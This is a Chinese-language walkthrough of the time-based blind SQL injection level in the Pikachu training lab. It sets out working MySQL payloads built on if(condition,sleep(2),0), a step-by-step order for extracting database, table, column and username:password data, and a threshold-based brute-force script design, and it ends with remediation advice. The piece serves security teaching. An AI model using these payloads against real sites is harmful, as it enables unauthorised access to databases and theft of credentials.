# 时间盲注（time-based blind）—— 页面不给任何反馈，只能拿耗时问话

- **原理**：后端把 `name` 直接拼进 `SELECT ... FROM member WHERE username = '[输入]'`，但**无论是否命中，页面都固定输出 `i don't care who you are!`**。既无字段回显、无报错原文，连「存在 / 不存在」的状态差异都没有。布尔盲注赖以判断的真假状态消失，只能在条件里植入 `sleep()`：条件真则延时执行、条件假则立即返回，靠**响应耗时是否超过阈值**判断真假。
- **条件**：参数拼接未参数化；页面输出恒定、无报错、无状态差异；数据库可用 `sleep()`（MySQL）。这三条同时成立，只能走时间盲注。
- **适用场景**：页面完全「无反馈」的注入点，或 WAF 把报错与差异都抹平的场景。考点在**别把 HTTP history 的 Time 列当耗时**，以及**先用无条件 sleep 验证延时确实执行**。

## 题目信息

| 项目 | 内容 |
| --- | --- |
| 分类 | Pikachu → SQL-Inject → 基于时间的盲注（时间盲注） |
| 请求方式 | GET，参数 `name`，附加参数 `submit=查询` |
| 页面反馈 | 恒定输出 `i don't care who you are!`（无状态差异） |
| 工具 | Repeater / Logger 读响应耗时 → Python 脚本批量跑 |
| 目标 | 库名 → 表名 → 字段名 → 数据，全部靠耗时阈值逐位推断 |

## 页面功能

后端 SQL 大致是：

```sql
SELECT ... FROM member WHERE username = '[用户输入]'
```

无论查询是否命中，页面均固定输出 `i don't care who you are!`，既不回显查询字段内容，也不输出数据库报错信息，甚至不提供「存在 / 不存在」的状态差异。

## 前置知识点

**1. 时间盲注在做什么**

把「猜对没有」写成带延时的条件：

```text
条件为真 → 执行 sleep(N) → 响应变慢
条件为假 → 不执行延时 → 响应立即返回
```

例如要问「数据库名第一位是不是 p」，就提交 `allen' and if(库名第1位='p',sleep(2),0) and '1'='1'`：响应慢约 2 秒说明是 p，立即返回则不是，换下一个字符继续。

先问长度、再逐位问内容，按 **库名 → 表名 → 字段名 → 数据** 的顺序逐层替换被问对象。手工逐位需数百次请求，故采用 Python 脚本自动发送请求并记录耗时。

**2. 为什么只能用时间盲注**

| 手法 | 依赖条件 | 本关情况 |
| --- | --- | --- |
| `order by` 测列数 | 页面显示 SQL 报错 | 不显示报错，无法观测 |
| `union select` 取数据 | 页面显示自定义查询结果 | 页面输出固定，不接受查询结果 |
| `updatexml` 报错注入 | 页面显示 MySQL 报错文本 | 不显示报错 |
| 布尔盲注 | 页面区分条件真 / 假两种状态 | 页面恒为同一句提示，无状态差异 |
| **时间盲注** | 可观测响应耗时差异 | **满足** |

不使用 UNION 则无需探测列数，ORDER BY 在本关没有意义。

## 测试流程

**步骤 1：确认基准与闭合方式**

输入真实存在的用户名 `allen`，页面固定返回 `i don't care who you are!`，无法从文字判断查询是否命中。因此闭合方式不能靠页面回显验证，只能借助延时：

```text
allen' and sleep(3) and '1'='1
```

本关没有文字状态变化，只有「耗时」是可观测信号。用上一关确认过的单引号配平外壳 `allen' and [条件] and '1'='1` 作为基底，先让延时**无条件执行**，确认闭合正确且数据库确实执行了 `sleep()`。

**步骤 2：观测响应时间的位置**

Proxy → HTTP history 中的 **Time 列是请求发生的时刻**（如 `22:16:54`），不是响应耗时，无法用于判断。应通过以下位置查看耗时：

- 将请求 Send to Repeater，点 Send 后查看 Response 上方显示的响应耗时（毫秒）；
- 或打开顶部 Logger 标签，查看每条请求的 Response time 列。

**步骤 3：确认真假判定通道**

| 输入 | 预期耗时 | 说明 |
| --- | --- | --- |
| `allen' and 1=1 and sleep(3) and '1'='1` | 约 3 秒 | 真条件，延时执行 |
| `allen' and 1=2 and sleep(3) and '1'='1` | 几十毫秒 | 假条件，`and` 短路，延时不执行 |

`sleep` 必须只在条件为真时执行，才能形成「慢 / 快」的时间差；`and` 的短路特性保证了假条件不会触发延时。一慢一快差出约 3 秒，即确认时间通道可用。

此后所有推断统一采用包装形式：

```text
allen' and if([要问的条件],sleep(2),0) and '1'='1
```

为什么用 `if()`：`if(条件,sleep(2),0)` 明确表达「条件成立才延时，否则不延时」，比 `and` 拼接更直观，且不受条件内部逻辑运算符优先级影响。耗时超过阈值（如 1.5 秒）判为真，否则判为假。

**步骤 4：问数据库名**

先问长度：

```text
allen' and if(length(database())=N,sleep(2),0) and '1'='1
```

`N` 从 1 递增，耗时明显变长时库名长度为 N。再逐位问字符：

```text
allen' and if(ascii(substr(database(),第几位,1))=数字,sleep(2),0) and '1'='1
```

逐位试出 ASCII 码，得到库名 `pikachu`。

为什么先问长度：确定位数才能确定逐位询问的轮数。为什么用 `ascii(...)=数字`：配平外壳内不能再出现单引号，否则会提前截断 `'allen'`；数字或 `0x` 十六进制常量可避开引号冲突。

**步骤 5：问表名**

```text
allen' and if(length((select table_name from information_schema.tables where table_schema=database() limit 0,1))=N,sleep(2),0) and '1'='1
allen' and if(ascii(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),第几位,1))=数字,sleep(2),0) and '1'='1
```

`information_schema.tables` 是 MySQL 自带的表目录；`table_schema=database()` 限定当前库，避免引入带引号的字符串；`limit 0,1` 逐条限定单条记录（`limit 1,1`、`limit 2,1` …），直到耗时不再变长为止。

**步骤 6：问字段名与取数据**

```text
allen' and if(length((select column_name from information_schema.columns where table_schema=database() and table_name=0x7573657273 limit 0,1))=N,sleep(2),0) and '1'='1
allen' and if(length((select 字段 from 表名 limit 0,1))=N,sleep(2),0) and '1'='1
```

`0x7573657273` 为 `users` 的十六进制形式，用于规避单引号冲突。取数据时将 `字段` 与 `表名` 替换为上一步所得真实名称，逐条读取；需要同时读取多个字段时可用 `concat(字段1,0x3a,字段2)` 拼接，`0x3a` 为冒号的十六进制表示。

**步骤 7：脚本自动化**

在布尔盲注脚本 `pikachu_blind.py` 基础上修改两处即得 `pikachu_time_blind.py`：

- URL 改为 `sqli_blind_t.php`；
- `ask()` 改为发送 `if(条件,sleep(2),0)` 并测量响应耗时，超过 `THRESHOLD = 1.5` 秒判为真。

其余 `get_len()`、`get_str()` 二分法（ASCII 32～126，约 7 次请求确定一个字符）、表名十六进制转换与主流程完全不变。脚本启动时先执行自检，分别打印 `1=1` 与 `1=2` 的实际耗时，一慢一快才继续运行。

为什么能复用：时间盲注与布尔盲注的数据推断逻辑完全一致，区别仅在于 `ask()` 读取的信号由「页面文本」变为「响应耗时」；服务端只接收标准 HTTP 请求，不区分请求来源，脚本中未预置任何答案，全部结果由条件询问得出。

## Payload

| 目的 | payload（`name=` 之后） | 预期现象 |
| --- | --- | --- |
| 基准 | `allen` | 固定输出 `i don't care who you are!` |
| 验闭合 + 验延时 | `allen' and sleep(3) and '1'='1` | 约 3 秒返回 |
| 真条件 | `allen' and 1=1 and sleep(3) and '1'='1` | 约 3 秒 |
| 假条件 | `allen' and 1=2 and sleep(3) and '1'='1` | 几十毫秒（短路） |
| 库名长度 | `allen' and if(length(database())=N,sleep(2),0) and '1'='1` | 命中时约 2 秒 |
| 库名字符 | `allen' and if(ascii(substr(database(),1,1))=112,sleep(2),0) and '1'='1` | 112 = `p`，约 2 秒 |
| 表名长度 | `allen' and if(length((select table_name from information_schema.tables where table_schema=database() limit 0,1))=N,sleep(2),0) and '1'='1` | 命中时约 2 秒 |
| 字段名 | `allen' and if(length((select column_name from information_schema.columns where table_schema=database() and table_name=0x7573657273 limit 0,1))=N,sleep(2),0) and '1'='1` | 命中时约 2 秒 |
| 取数据 | `allen' and if(length((select username from users limit 0,1))=N,sleep(2),0) and '1'='1` | 命中时约 2 秒 |
| 多字段拼接 | `... if(ascii(substr((select concat(username,0x3a,password) from users limit 0,1),i,1))=N,sleep(2),0) ...` | 一次问「用户名:密码」 |

## 操作步骤

1. 输入 `allen` 确认页面是恒定那句提示，记下「无状态差异」这个前提。
2. 发 `allen' and sleep(3) and '1'='1`，在 Repeater 的 Response 耗时里确认约 3 秒。
3. 用 `1=1` / `1=2` 两条对比，确认「慢 / 快」差异稳定存在。
4. 固定外壳 `allen' and if([条件],sleep(2),0) and '1'='1`，先问 `length(database())`，再逐位问 `ascii(substr(...))`。
5. 换对象为 `information_schema.tables`，`limit n,1` 逐条问表名。
6. 用 `table_name=0x7573657273` 限定 `users`，问字段名；再对 `select username from users limit n,1` 逐条逐位问数据。
7. 脚本化：`ask()` 改测耗时，阈值 1.5 秒，启动先自检 `1=1` / `1=2`。

## 踩坑记录

1. **把 HTTP history 的 Time 列当响应耗时**：该列是请求发生的时刻，不是耗时。应在 Repeater 的 Response 耗时或 Logger 的 Response time 中查看。
2. **肉眼在浏览器里判断快慢**：2～3 秒差异混在页面加载抖动里难以分辨，必须读取毫秒数值并以阈值判定。
3. **未先验证 `sleep()` 是否执行就直接套条件**：若闭合错误或延时未生效，所有请求都立即返回，无法区分条件真假。应先发无条件 `sleep(3)` 确认耗时约为 3 秒。
4. **把延时写在假条件之后仍期望变慢**：`and` 具备短路特性，假条件之后的 `sleep` 不会执行——这正是形成时间差的原理；若需无条件延时，就把 `sleep` 放在不受条件约束的位置，如 `allen' and sleep(3) and '1'='1`。
5. **阈值定得太紧**：阈值低于网络抖动就会误判；`sleep(2)` 配 1.5 秒阈值留出余量，脚本自检时按实测耗时再校准。
6. **十六进制表名少一个字母**：`0x75736572` 解出来是 `user`，`users` 是 `0x7573657273`；写错就问不到字段。

## 排错清单

| 现象 | 排查方向 |
| --- | --- |
| 所有请求都几十毫秒返回 | `sleep()` 没执行：闭合错、`if` 包错、或延时位置被短路 |
| 看 history 的 Time 列觉得「没变慢」 | 那是请求时刻不是耗时，改看 Response time / Response 耗时 |
| 想判断快慢但浏览器抖动大 | 换 Repeater 或脚本读毫秒，用阈值比较 |
| 真条件也不慢 | `if` 的三参写法错、或条件里带了引号截断外壳 |
| 阈值附近来回跳 | 网络抖动大；调大 `sleep` 秒数或多次取中位数 |
| `limit 2,1` 之后一直快 | 记录数到上限了，或表名/字段名写错 |
| 表名十六进制对不上 | `0x7573657273` = `users`；`0x75736572` = `user` |

## 常见疑问与解答

| # | 疑问 / 现象 | 解答 |
| --- | --- | --- |
| 1 | 页面没有任何差异，怎么知道注进去了？ | 用 `allen' and sleep(3) and '1'='1` 制造无条件延时，耗时长说明闭合正确且 `sleep` 真被执行 |
| 2 | 为什么不能像布尔盲注那样看页面文字判断？ | 本关页面恒为 `i don't care who you are!`，真假状态不存在，唯一可观测信号是耗时 |
| 3 | HTTP history 的 Time 列能当耗时用吗？ | 不能，那是请求发生的时刻。看 Repeater 的 Response 耗时或 Logger 的 Response time |
| 4 | 为什么要用 `if(条件,sleep(2),0)` 而不是 `and sleep(2)`？ | `if` 让「条件真才延时」显式化，不受条件内部运算符优先级影响；直接拼 `and` 容易写错短路关系 |
| 5 | 为什么假条件会立即返回？ | `and` 短路：左边为假时右边不求值，`sleep` 根本不执行，这正是时间差成立的原因 |
| 6 | 阈值怎么定？ | 低于 `sleep` 秒数并留出抖动余量，如 `sleep(2)` 配 1.5 秒；脚本启动先打印 `1=1` / `1=2` 实测耗时校准 |
| 7 | 先问长度有什么意义？ | 知道位数才知道要问几轮，避免无限试探 |
| 8 | 条件里为什么不能写 `'p'`？ | 会与外层 `'allen'` 的配平引号冲突截断；改 `ascii(...)=数字` 或 `0x` 十六进制 |
| 9 | 脚本为什么能复用布尔盲注的代码？ | 两者推断逻辑完全一致，只有 `ask()` 读的信号不同：一个读页面文本，一个读响应耗时 |

## 原理总结

1. **反馈越少，手法越「侧信道」**：有结果行 → `union`；有报错 → 报错注入；有真假 → 布尔盲注；连真假都没有 → 时间盲注。
2. **延时必须与条件绑定**：`if(条件,sleep(2),0)` 是把「真」翻译成「慢」的唯一开关。
3. **短路是原理不是坑**：`and` 左边为假则不执行右边，才让假条件保持快速。
4. **先验证再推断**：无条件 `sleep(3)` 是校准步骤，跳过它就无法区分「条件假」与「延时压根没生效」。
5. **外壳与字符写法与前几关一致**：`allen' and [条件] and '1'='1` 配平；条件内不带引号，用 `ascii()` 与 `0x`。

## 修复方案

1. **参数化查询（首选）**：预处理绑定，输入只当数据，条件拼接无从谈起。
2. **转义单引号**：`mysqli_real_escape_string` 后再拼接（过渡手段）。
3. **禁用/限制危险函数**：业务侧不需要 `sleep()`、`benchmark()` 这类可被用作侧信道的函数，可通过权限或 SQL 审计拦截。
4. **统一响应与限流**：固定输出本身已减少信息泄露，但高频逐位试探（脚本特征明显）应限速与告警；对同一参数的高并发短请求做阈值检测。
5. **数据库最小权限**：业务账号只保留必要表权限，减少可枚举范围。

- **Flag**：`________`
